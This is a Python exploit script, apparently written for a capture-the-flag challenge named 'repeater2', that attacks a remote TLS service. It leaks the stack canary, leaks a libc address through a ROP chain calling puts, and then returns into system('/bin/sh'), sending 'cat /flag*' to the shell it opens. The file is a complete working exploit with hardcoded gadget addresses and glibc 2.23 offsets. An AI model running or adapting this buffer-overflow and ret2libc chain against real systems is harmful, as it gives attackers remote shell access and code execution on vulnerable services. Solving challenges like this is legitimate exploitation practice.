#!/usr/bin/env python3
# repeater2 远程打靶 —— 复用第一批 repeater 的 exp（BuildID 相同），canary leak + ret2libc (glibc 2.23)
import socket, ssl, time, struct, sys

host = "somzhogtqlki2fcojgdq7mvwkq.env.ctf2.wetolink.com"
ip = "117.21.200.176"
port = 9997

POP_RDI = 0x400933
RET = 0x4005f9
MAIN = 0x4007d9
PUTS_PLT = 0x400610
PUTS_GOT = 0x601018

PUTS_OFF = 0x6f6a0
SYSTEM_OFF = 0x453a0
BINSH_OFF = 0x18ce57

def p64(x): return struct.pack("<Q", x)
def u64(b):  return struct.unpack("<Q", b.ljust(8, b"\x00"))[0]

def connect():
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    return ctx.wrap_socket(socket.create_connection((ip, port), timeout=15), server_hostname=host)

def recvuntil(s, marker, timeout=8):
    data = b""
    s.settimeout(timeout)
    while not data.endswith(marker):
        try:
            d = s.recv(1)
        except Exception:
            break
        if not d:
            break
        data += d
    return data

s = connect()

# stage 1: leak canary
recvuntil(s, b"Please enter it to me:")
s.sendall(b"A" * 40 + b"B")
leak = recvuntil(s, b"\n")
canary = b"\x00" + leak[41:48]
recvuntil(s, b"Do you want to continue?")
s.sendall(b"0\n")

# stage 2: leak puts
recvuntil(s, b"Please enter it to me:")
payload = b"A" * 40 + canary + b"B" * 8 + p64(POP_RDI) + p64(PUTS_GOT) + p64(PUTS_PLT) + p64(MAIN)
s.sendall(payload)
recvuntil(s, b"Do you want to continue?")
s.sendall(b"1\n")
recvuntil(s, b"hah,you are so stupid!!!\n")
puts_addr = u64(recvuntil(s, b"\n").rstrip(b"\n"))
libc_base = puts_addr - PUTS_OFF
system = libc_base + SYSTEM_OFF
binsh = libc_base + BINSH_OFF

# stage 3: system("/bin/sh")
recvuntil(s, b"Please enter it to me:")
payload = b"A" * 40 + canary + b"B" * 8 + p64(RET) + p64(POP_RDI) + p64(binsh) + p64(system)
s.sendall(payload)
recvuntil(s, b"Do you want to continue?")
s.sendall(b"1\n")
time.sleep(0.5)
s.sendall(b"cat /flag* 2>&1; echo DONE\n")
time.sleep(1)
out = b""
s.settimeout(2)
try:
    while True:
        d = s.recv(4096)
        if not d:
            break
        out += d
except Exception:
    pass
sys.stdout.buffer.write(b"=== OUTPUT ===\n" + out + b"\n")
s.close()
